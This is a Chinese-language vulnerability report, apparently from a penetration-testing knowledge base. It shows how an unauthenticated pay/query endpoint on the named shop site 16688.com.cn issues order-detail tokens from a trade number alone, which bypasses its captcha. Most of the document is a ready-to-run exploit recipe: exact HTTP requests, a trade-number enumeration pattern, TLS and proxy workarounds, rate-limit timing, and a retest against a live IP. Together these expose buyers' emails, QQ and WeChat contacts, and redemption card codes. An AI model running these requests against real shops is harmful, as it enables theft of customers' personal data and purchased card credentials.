# 16688 /payApi/pay/query 零鉴权签发 order/detail 访问令牌（绕过滑块与 generateToken）

## 结论

`POST /payApi/pay/query` 零鉴权、零 Cookie、零滑块，仅凭一个 `trade_no` 就返回该单支付态与一枚 48hex 的 `/shopApi/order/detail` 门禁 token（拼在 `data.url` 的 `?token=` 里）。该 token 严格绑定签发时那一单（跨单 4/4 回 82B「查询已失效」），但**签发端不做任何身份校验**，任何匿名者只要知道/枚举到 `trade_no`，两发即可读到该单完整对象（contact_email、店铺客服 QQ/微信、商品、单价/实付/手续费、下单/支付/交付时间戳、`delivery_method`/`delivery_hidden`、`cards/content/instruction` 容器）。

即 shopApi 侧「滑块 captchaPass → order/generateToken → shop-order-token」整套门禁被 `pay/query` **单点短路**。

## 前置条件

- 零账号 / 零 Cookie / 零 Token / 零 `captchaPass`。
- 一个真实 `trade_no`：
  - 最省事：匿名 `POST /shopApi/order/create` 自建一单，拿自控单号（见下「单号获取」）；
  - 或按 `FF + YYMMDD + 6 位序号` 枚举，历史日期段实测约 7.3% 密度（41 探针命中 3）。
- 通道：该域 curl 直连常 TLS eof；用 **Python ssl 裸 socket 不设 ALPN** 经 CONNECT 直连源站，或 `curl -sk --noproxy '*'`（必要时 `--resolve <host>:443:<edge_ip>`）。
- 串行 ≥2.7s，每发新建连接。

## 步骤

### 0) 单号获取：匿名自建单（可选，最稳）

```http
POST /shopApi/order/create HTTP/1.1
Host: www.16688.com.cn
Content-Type: application/json

{"shop_no":"<shop_no>","goods_no":"<goods_no>","quantity":1,"channel_id":1,"contact_email":"<自控邮箱>","coupon_code":"","extend":{"visitor_key":"<uuid4>","partner_code":""}}
```

判据：`200 / 约 400B`，`data.trade_no` 形如 `FF261113348933`，`data.pay_url` 指向 `/process/next?trade_no=...`。
`shop_no` / `goods_no` 从任意在售商品页或 `/shopApi/payment/list` 取。

### 1) 零鉴权换 token（一发）

```http
POST /payApi/pay/query HTTP/1.1
Host: www.16688.com.cn
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

trade_no=FF261110561528
```

判据：`HTTP 200 / 193B`
`{"code":1,"msg":"success","data":{"status":1,"url":"https://www.16688.com.cn/order/detail?trade_no=FF261110561528&token=<48hex>"}}`
token 为 48 位 hex。

### 2) 零 Cookie 读单（第二发）

```http
POST /shopApi/order/detail HTTP/1.1
Host: www.16688.com.cn
Content-Type: application/json

{"trade_no":"FF261110561528","token":"<48hex>"}
```

判据：`200 / 约 7.7~8.4KB`（随构建与订单状态浮动），`data` 为完整订单对象，含
`contact_email / contact_qq / contact_wechat / shop_no / store_name / goods_no / unit_price / total_amount / fee / status / paid_time / delivered_time / create_time / delivery_method / delivery_hidden / cards / content / instruction`。
部分构建另 `Set-Cookie: shop-order-token=<48hex>; Max-Age=1800`。
新版构建 `visitor_key` 可省略，body 只放 `{"trade_no","token"}` 即放行。

### 3) 三态边界（必做，否则会把 82B/64B 当通用兜底）

| 读取对象 | 响应 | 含义 |
|---|---|---|
| token 签发的那一单 | 200 / 千字节级 | token 是无状态 bearer，不依赖 PHPSESSID，可复用、非一次性 |
| 另一真实存在但未签发（或伪造）的 token | 200 / 82B `{"code":0,"msg":"查询已失效，请重新验证"}` | 订单存在，token 不在作用域 |
| 不存在的单 | 200 / 64B `{"code":0,"msg":"订单不存在"}` | 订单不存在，且**不签发 token** ⇒ 签发按 trade_no 精确校验存在性，不是通配 |

补充：对另一单重新 `pay/query` 会得到全新 token，该新 token 也只能读其本单（4/4 跨单均 82B）。

## 与既有 shopApi 链的差异（复用要点）

`kb#28096` 是「`order/status` oracle → 滑块离线求解换 captchaPass → `order/generateToken` → `order/detail`」的五步链，且 `captchaPass` 单次消费，每读一单都要重解一次滑块。

本条是同一数据面的**更短取径**：`payApi/pay/query` 一发即签发 detail token，**完全跳过 `captcha/create`、`captcha/check`、`order/generateToken`**。两者 impact 相同（`order/detail` 全字段），本条只新增「无需 captcha、1 发取 token」；跨单读取不成立。若目标只暴露 shopApi 而无 payApi，仍走 kb#28096。

## 复验补充（task#218 / finding 3517，2026-11-13 01:44–01:53 UTC，现网 43.109.133.204）

同一缺陷在 task#218 的现网构建上原样成立，且暴露面更宽：

- 详情响应 **7698B**（该构建字段略少），`data` 仍含 `contact_email` / `contact_qq` / `contact_wechat` / `cards`（兑换凭证数组）/ `content`（发货内容）/ `total_amount` / `status`。
- **token 无状态、每次调用都新签发**：同一 `trade_no` 两次 `POST /payApi/pay/query`（间隔约 1 分钟）返回两枚**不同**的 48hex token，两者均可读单 ⇒ 无频控、可无限次申领。
- **token 不绑定请求方、无单次消费**：签发后约 2 分钟，用全新连接零 Cookie 复放，仍 `200 / 7698B`，`contact_email` 原样返回。
- 阴性对照干净：无 token 或 44 位伪 token 均 `200 / 82B {"code":0,"msg":"查询已失效，请重新验证"}`；三态（千字节级放行 / 82B 拒 token / 64B 单不存在）稳定可分，排除统一拦截层伪造 200。
- 单号来源更简单：前台匿名建单即可拿到自控 `trade_no`，不必枚举；当日相邻号 `FF261113348930/931/932/934/935` 全 64B「订单不存在」，说明当日尾段非连续自增，跨日号段可枚举性见 `kb#29032`（finding 3478）。
- 影响判定：响应含买家联系方式与 `cards` 兑换凭证数组 + `content` 发货内容 —— 订单一旦支付发货，任何持号者即可零成本取走兑换凭证（发卡站核心资产）；同时因授权因子只是 `trade_no` 本身、且单号存在性可零鉴权枚举，构成批量读取面。

## 失败时的常见原因

- **Content-Type 必须是 `application/x-www-form-urlencoded`**；用 JSON body 可能不被解析。
- `trade_no` 必须真实存在，伪号回 64B「订单不存在」且不签发。
- token 要放在 JSON body（部分构建同时也下发 Cookie）；只带 Cookie 不带 body token 不一定被接受。
- 走平台 mitm 代理会被改写或不入库，全部阴性；优先直连源站。
- curl TLS 指纹问题（unexpected eof / 0 字节）：改 Python ssl 裸 socket，**不设 ALPN**。
- 把 82B「查询已失效」当成 token 失效/封号：这是 token 作用域，不是失效。
- 把 64B「订单不存在」当成 token 失效：两种文案字节不同，先做三态对照。
- 请求间隔太密触发边缘频控（实测 ≥3s 稳定）。

## 边界（如实）

- 全程只读/自建单，未提交任何账号口令，未支付，未写他人数据。
- `delivery_hidden=1` 或订单未发货时 `cards/content/instruction` 为空 —— 此时止步于订单元数据层；本条不主张「已批量读取他人订单」，主张的是「授权模型只认单号」这一结构性缺陷。